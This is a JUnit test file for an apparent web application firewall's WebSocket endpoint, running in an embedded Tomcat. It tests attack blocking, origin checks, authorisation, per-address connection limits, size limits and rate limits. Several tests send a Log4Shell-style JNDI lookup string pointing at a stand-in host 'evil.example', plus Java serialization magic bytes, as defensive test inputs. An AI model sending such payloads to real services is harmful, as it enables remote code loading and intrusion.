package com.aiwaf.websocket;

import com.aiwaf.core.AiwafConfig;
import jakarta.websocket.Endpoint;
import jakarta.websocket.EndpointConfig;
import jakarta.websocket.MessageHandler;
import jakarta.websocket.Session;
import jakarta.websocket.server.ServerContainer;
import jakarta.websocket.server.ServerEndpointConfig;
import org.apache.catalina.Context;
import org.apache.catalina.servlets.DefaultServlet;
import org.apache.catalina.startup.Tomcat;
import org.apache.tomcat.websocket.server.WsSci;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.WebSocket;
import java.nio.ByteBuffer;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.concurrent.CompletableFuture;
import java.util.concurrent.CompletionStage;
import java.util.concurrent.CopyOnWriteArrayList;
import java.util.concurrent.TimeUnit;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;

/** AiwafEndpoint in a real Tomcat WebSocket container, with the JDK's WebSocket client. */
class AiwafEndpointTest {
    private static Tomcat tomcat;
    private static int port;
    static final List<String> SEEN = new CopyOnWriteArrayList<>();

    /** Echoes text with a handler class that names its type. */
    public static final class Echo extends Endpoint {
        @Override
        public void onOpen(Session session, EndpointConfig config) {
            session.addMessageHandler(new MessageHandler.Whole<String>() {
                @Override
                public void onMessage(String message) {
                    SEEN.add(message);
                    session.getAsyncRemote().sendText("got " + message);
                }
            });
        }
    }

    /** Buffers text in parts via MessageHandler.Partial<String>. */
    public static final class PartialText extends Endpoint {
        @Override
        public void onOpen(Session session, EndpointConfig config) {
            session.addMessageHandler(String.class, (MessageHandler.Partial<String>) (part, last) -> {
                SEEN.add((last ? "final:" : "part:") + part);
                if (last) {
                    session.getAsyncRemote().sendText("got " + part);
                }
            });
        }
    }

    /** Takes text by lambda, with the type named, and binary in parts. */
    public static final class Mixed extends Endpoint {
        @Override
        public void onOpen(Session session, EndpointConfig config) {
            session.addMessageHandler(String.class, message -> {
                SEEN.add(message);
                session.getAsyncRemote().sendText("got " + message);
            });
            session.addMessageHandler(ByteBuffer.class, (MessageHandler.Partial<ByteBuffer>) (part, last) -> SEEN.add("bytes"));
        }
    }

    /** Answers every message with a large asynchronous send, still being written when the next arrives. */
    public static final class BigEcho extends Endpoint {
        @Override
        public void onOpen(Session session, EndpointConfig config) {
            session.addMessageHandler(String.class, message -> session.getAsyncRemote().sendText("x".repeat(2_000_000)));
        }
    }

    /** Records each connection it hears of opening and closing. */
    public static final class Opened extends Endpoint {
        final List<String> events = new CopyOnWriteArrayList<>();

        @Override
        public void onOpen(Session session, EndpointConfig config) {
            events.add("open");
        }

        @Override
        public void onClose(Session session, jakarta.websocket.CloseReason reason) {
            events.add("close");
        }
    }

    static final Opened GATED = new Opened();

    private static ServerEndpointConfig gated(String path, AiwafConfig config,
                                              java.util.function.Predicate<jakarta.websocket.server.HandshakeRequest> authorize) {
        return ServerEndpointConfig.Builder.create(AiwafEndpoint.class, path)
                .configurator(new AiwafEndpoint.Handshake(GATED, config, authorize)).build();
    }

    private static ServerEndpointConfig endpoint(String path, Endpoint inner, AiwafConfig config) {
        return ServerEndpointConfig.Builder.create(AiwafEndpoint.class, path).configurator(new ServerEndpointConfig.Configurator() {
            @Override
            public <T> T getEndpointInstance(Class<T> type) {
                return type.cast(new AiwafEndpoint(inner, config));
            }
        }).build();
    }

    @BeforeAll
    static void start() throws Exception {
        Path base = Files.createTempDirectory("aiwaf-ws-");
        AiwafConfig config = new AiwafConfig();
        tomcat = new Tomcat();
        tomcat.setBaseDir(base.toString());
        tomcat.setPort(0);
        Context context = tomcat.addContext("", base.toString());
        context.addServletContainerInitializer(new WsSci(), null);
        Tomcat.addServlet(context, "default", new DefaultServlet());
        context.addServletMappingDecoded("/", "default");
        tomcat.getConnector();
        tomcat.start();
        // Endpoints can be added once the container is up, before any handshake.
        ServerContainer container = (ServerContainer) context.getServletContext().getAttribute(ServerContainer.class.getName());
        container.addEndpoint(endpoint("/echo", new Echo(), config));
        container.addEndpoint(endpoint("/mixed", new Mixed(), config));
        container.addEndpoint(endpoint("/big", new BigEcho(), config));
        container.addEndpoint(endpoint("/partial", new PartialText(), config));
        AiwafConfig small = new AiwafConfig();
        small.requestBodyInspectionBytes = 64;
        container.addEndpoint(endpoint("/partial-small", new PartialText(), small));
        AiwafConfig monitor = new AiwafConfig().applyProfile("monitor");
        monitor.requestBodyInspectionBytes = 64;
        container.addEndpoint(endpoint("/partial-monitor", new PartialText(), monitor));
        AiwafConfig origins = new AiwafConfig();
        origins.websocketAllowedOrigins = List.of("https://app.example.com", "https://*.example.org");
        container.addEndpoint(gated("/gated-origin", origins, null));
        container.addEndpoint(gated("/gated-auth", new AiwafConfig(),
                request -> List.of("ok").equals(request.getHeaders().get("x-token"))));
        AiwafConfig limited = new AiwafConfig();
        limited.websocketMaxConnectionsPerIp = 1;
        container.addEndpoint(gated("/gated-limit", limited, null));
        AiwafConfig watched = new AiwafConfig().applyProfile("monitor");
        watched.websocketMaxConnectionsPerIp = 1;
        watched.websocketAllowedOrigins = List.of("https://app.example.com");
        container.addEndpoint(gated("/gated-monitor", watched, request -> false));
        AiwafConfig rate = new AiwafConfig();
        rate.websocketMaxMessages = 2;
        rate.websocketMessageWindowSeconds = 60;
        container.addEndpoint(endpoint("/rate", new Echo(), rate));
        container.addEndpoint(endpoint("/rate-partial", new PartialText(), rate));
        port = tomcat.getConnector().getLocalPort();
    }

    @AfterAll
    static void stop() throws Exception {
        tomcat.stop();
        tomcat.destroy();
    }

    /** A client that records replies and the close code. */
    private static final class Client implements WebSocket.Listener {
        final List<String> replies = new CopyOnWriteArrayList<>();
        final CompletableFuture<Integer> closed = new CompletableFuture<>();
        final CompletableFuture<Void> replied = new CompletableFuture<>();

        @Override
        public CompletionStage<?> onText(WebSocket socket, CharSequence data, boolean last) {
            replies.add(data.toString());
            replied.complete(null);
            socket.request(1);
            return null;
        }

        @Override
        public CompletionStage<?> onClose(WebSocket socket, int status, String reason) {
            closed.complete(status);
            return null;
        }
    }

    private static WebSocket connect(String path, Client client) throws Exception {
        return HttpClient.newHttpClient().newWebSocketBuilder()
                .buildAsync(URI.create("ws://127.0.0.1:" + port + path), client).get(10, TimeUnit.SECONDS);
    }

    @Test
    void textReachesTheEndpointUntilAnAttackClosesTheSession() throws Exception {
        SEEN.clear();
        Client client = new Client();
        WebSocket socket = connect("/echo", client);
        socket.sendText("hello there", true).get(10, TimeUnit.SECONDS);
        client.replied.get(10, TimeUnit.SECONDS);
        socket.sendText("{\"q\": \"${jndi:ldap://evil.example/a}\"}", true).get(10, TimeUnit.SECONDS);
        assertEquals(1008, client.closed.get(10, TimeUnit.SECONDS));
        assertEquals(List.of("hello there"), SEEN);
        assertEquals(List.of("got hello there"), client.replies);
    }

    @Test
    void anAttackDuringALargeAsyncReplyStillClosesWithPolicyViolation() throws Exception {
        // Closing while the reply is still being written dropped the connection (1006).
        for (int round = 0; round < 25; round++) {
            Client client = new Client();
            WebSocket socket = connect("/big", client);
            socket.sendText("hello", true).get(10, TimeUnit.SECONDS);
            socket.sendText("{\"q\": \"${jndi:ldap://evil.example/a}\"}", true).get(10, TimeUnit.SECONDS);
            assertEquals(1008, client.closed.get(15, TimeUnit.SECONDS), "round " + round);
        }
    }

    @Test
    void lambdaAndPartialHandlersAreCheckedToo() throws Exception {
        SEEN.clear();
        Client client = new Client();
        WebSocket socket = connect("/mixed", client);
        socket.sendText("hello", true).get(10, TimeUnit.SECONDS);
        client.replied.get(10, TimeUnit.SECONDS);
        socket.sendBinary(ByteBuffer.wrap(new byte[] {(byte) 0xac, (byte) 0xed, 0, 5, 's', 'r'}), true).get(10, TimeUnit.SECONDS);
        assertEquals(1008, client.closed.get(10, TimeUnit.SECONDS));
        assertEquals(List.of("hello"), SEEN);
    }

    @Test
    void aHandlerWhoseTypeCantBeReadIsRefused() {
        MessageHandler.Whole<String> lambda = message -> {};
        assertNull(AiwafEndpoint.messageType(lambda));
        assertEquals(String.class, AiwafEndpoint.messageType(new MessageHandler.Whole<String>() {
            @Override
            public void onMessage(String message) {}
        }));
        Session session = (Session) java.lang.reflect.Proxy.newProxyInstance(Session.class.getClassLoader(), new Class<?>[] {Session.class},
                (proxy, method, args) -> null);
        Endpoint inner = new Endpoint() {
            @Override
            public void onOpen(Session opened, EndpointConfig config) {
                opened.addMessageHandler(lambda);
            }
        };
        assertThrows(IllegalArgumentException.class, () -> new AiwafEndpoint(inner, new AiwafConfig()).onOpen(session, null));
    }

    @Test
    void partialTextMessagesAreAssembledBeforeInspectionAndCleanPartsReachHandlerComplete() throws Exception {
        SEEN.clear();
        Client client = new Client();
        WebSocket socket = connect("/partial", client);
        socket.sendText("hello ", false).get(10, TimeUnit.SECONDS);
        socket.sendText("there", false).get(10, TimeUnit.SECONDS);
        // Nothing handed to the app while the message is still partial.
        assertEquals(List.of(), SEEN);
        socket.sendText("!", true).get(10, TimeUnit.SECONDS);
        client.replied.get(10, TimeUnit.SECONDS);
        assertEquals(List.of("final:hello there!"), SEEN);
        assertEquals(List.of("got hello there!"), client.replies);
    }

    @Test
    void splitPayloadAcrossPartialFramesClosesWith1008AndReachesNoHandler() throws Exception {
        SEEN.clear();
        Client client = new Client();
        WebSocket socket = connect("/partial", client);
        socket.sendText("{\"q\":\"${jndi:ldap://", false).get(10, TimeUnit.SECONDS);
        socket.sendText("evil.example/a}\"}", true).get(10, TimeUnit.SECONDS);
        assertEquals(1008, client.closed.get(10, TimeUnit.SECONDS));
        assertEquals(List.of(), SEEN);

        SEEN.clear();
        Client binClient = new Client();
        WebSocket binSocket = connect("/mixed", binClient);
        binSocket.sendBinary(ByteBuffer.wrap(new byte[] {(byte) 0xac, (byte) 0xed, 0}), false).get(10, TimeUnit.SECONDS);
        binSocket.sendBinary(ByteBuffer.wrap(new byte[] {5, 's', 'r'}), true).get(10, TimeUnit.SECONDS);
        assertEquals(1008, binClient.closed.get(10, TimeUnit.SECONDS));
        assertEquals(List.of(), SEEN);
    }

    @Test
    void cumulativeSizeLimitAcrossPartialFramesClosesWith1009() throws Exception {
        SEEN.clear();
        Client client = new Client();
        WebSocket socket = connect("/partial-small", client);
        socket.sendText("a".repeat(40), false).get(10, TimeUnit.SECONDS);
        socket.sendText("b".repeat(40), true).get(10, TimeUnit.SECONDS);
        assertEquals(1009, client.closed.get(10, TimeUnit.SECONDS));
        assertEquals(List.of(), SEEN);
    }

    @Test
    void partialMonitorPassesSplitAndOversizedMessagesWithoutClosing() throws Exception {
        SEEN.clear();
        Client client = new Client();
        WebSocket socket = connect("/partial-monitor", client);
        socket.sendText("${jndi:ldap://", false).get(10, TimeUnit.SECONDS);
        socket.sendText("evil.example/a}", true).get(10, TimeUnit.SECONDS);
        client.replied.get(10, TimeUnit.SECONDS);
        assertEquals(List.of("final:${jndi:ldap://evil.example/a}"), SEEN);

        SEEN.clear();
        socket.sendText("a".repeat(40), false).get(10, TimeUnit.SECONDS);
        socket.sendText("b".repeat(40), true).get(10, TimeUnit.SECONDS);
        // Both flushed parts reach the handler without closing.
        long deadline = System.nanoTime() + TimeUnit.SECONDS.toNanos(5);
        while (SEEN.size() < 2 && System.nanoTime() < deadline) {
            Thread.sleep(20);
        }
        assertEquals(List.of("part:" + "a".repeat(40), "final:" + "b".repeat(40)), SEEN);
    }

    private static WebSocket connect(String path, Client client, String... headers) throws Exception {
        WebSocket.Builder builder = HttpClient.newHttpClient().newWebSocketBuilder();
        for (int i = 0; i < headers.length; i += 2) builder.header(headers[i], headers[i + 1]);
        return builder.buildAsync(URI.create("ws://127.0.0.1:" + port + path), client).get(10, TimeUnit.SECONDS);
    }

    @Test
    void anOriginNotAllowedIsRefusedDuringTheHandshake() throws Exception {
        GATED.events.clear();
        Exception refused = assertThrows(Exception.class, () -> connect("/gated-origin", new Client(), "Origin", "https://evil.example.net"));
        assertEquals(403, ((java.net.http.WebSocketHandshakeException) refused.getCause()).getResponse().statusCode());
        connect("/gated-origin", new Client(), "Origin", "https://app.example.com").sendClose(1000, "").get(10, TimeUnit.SECONDS);
        connect("/gated-origin", new Client(), "Origin", "https://chat.example.org").sendClose(1000, "").get(10, TimeUnit.SECONDS);
        // A client sending no Origin isn't a browser on another site.
        connect("/gated-origin", new Client()).sendClose(1000, "").get(10, TimeUnit.SECONDS);
        waitFor(() -> GATED.events.size() == 6);
        assertEquals(List.of("open", "close", "open", "close", "open", "close"), GATED.events);
    }

    @Test
    void anUnauthorizedHandshakeClosesWith1008BeforeTheEndpointOpens() throws Exception {
        GATED.events.clear();
        Client client = new Client();
        connect("/gated-auth", client, "X-Token", "nope");
        assertEquals(1008, client.closed.get(10, TimeUnit.SECONDS));
        Client allowed = new Client();
        connect("/gated-auth", allowed, "X-Token", "ok").sendClose(1000, "").get(10, TimeUnit.SECONDS);
        waitFor(() -> GATED.events.size() == 2);
        assertEquals(List.of("open", "close"), GATED.events);
    }

    @Test
    void connectionsPastThePerAddressLimitCloseWith1008AndFreeTheirPlaceOnClose() throws Exception {
        GATED.events.clear();
        Client first = new Client();
        WebSocket held = connect("/gated-limit", first);
        Client second = new Client();
        connect("/gated-limit", second);
        assertEquals(1008, second.closed.get(10, TimeUnit.SECONDS));
        held.sendClose(1000, "").get(10, TimeUnit.SECONDS);
        first.closed.get(10, TimeUnit.SECONDS);
        waitFor(() -> GATED.events.size() == 2);
        // The first one's place is free again.
        Client third = new Client();
        connect("/gated-limit", third).sendClose(1000, "").get(10, TimeUnit.SECONDS);
        assertEquals(1000, third.closed.get(10, TimeUnit.SECONDS));
        waitFor(() -> GATED.events.size() == 4);
        assertEquals(List.of("open", "close", "open", "close"), GATED.events);
    }

    @Test
    void monitorModeLogsHandshakeRefusalsAndLetsTheConnectionIn() throws Exception {
        GATED.events.clear();
        Client first = new Client();
        WebSocket one = connect("/gated-monitor", first, "Origin", "https://evil.example.net");
        Client second = new Client();
        WebSocket two = connect("/gated-monitor", second, "Origin", "https://evil.example.net");
        waitFor(() -> GATED.events.size() == 2);
        assertEquals(List.of("open", "open"), GATED.events);
        one.sendClose(1000, "").get(10, TimeUnit.SECONDS);
        two.sendClose(1000, "").get(10, TimeUnit.SECONDS);
        assertEquals(1000, first.closed.get(10, TimeUnit.SECONDS));
        assertEquals(1000, second.closed.get(10, TimeUnit.SECONDS));
    }

    private static void waitFor(java.util.function.BooleanSupplier done) throws InterruptedException {
        long deadline = System.nanoTime() + TimeUnit.SECONDS.toNanos(10);
        while (!done.getAsBoolean() && System.nanoTime() < deadline) Thread.sleep(10);
    }

    @Test
    void aClientSendingTooFastIsClosedWith1008() throws Exception {
        for (String path : List.of("/rate", "/rate-partial")) {
            SEEN.clear();
            Client client = new Client();
            WebSocket socket = connect(path, client);
            // Each reply is awaited: the endpoints answer with async sends, and Tomcat refuses one
            // that starts while another is still being written, closing the connection abnormally.
            socket.sendText("one", true).get(10, TimeUnit.SECONDS);
            waitFor(() -> client.replies.size() == 1);
            // A message in parts counts once.
            socket.sendText("tw", false).get(10, TimeUnit.SECONDS);
            socket.sendText("o", true).get(10, TimeUnit.SECONDS);
            waitFor(() -> client.replies.size() == 2);
            socket.sendText("three", true).get(10, TimeUnit.SECONDS);
            assertEquals(1008, client.closed.get(10, TimeUnit.SECONDS));
            assertEquals(path.equals("/rate") ? List.of("one", "two") : List.of("final:one", "final:two"), SEEN);
        }
    }
}
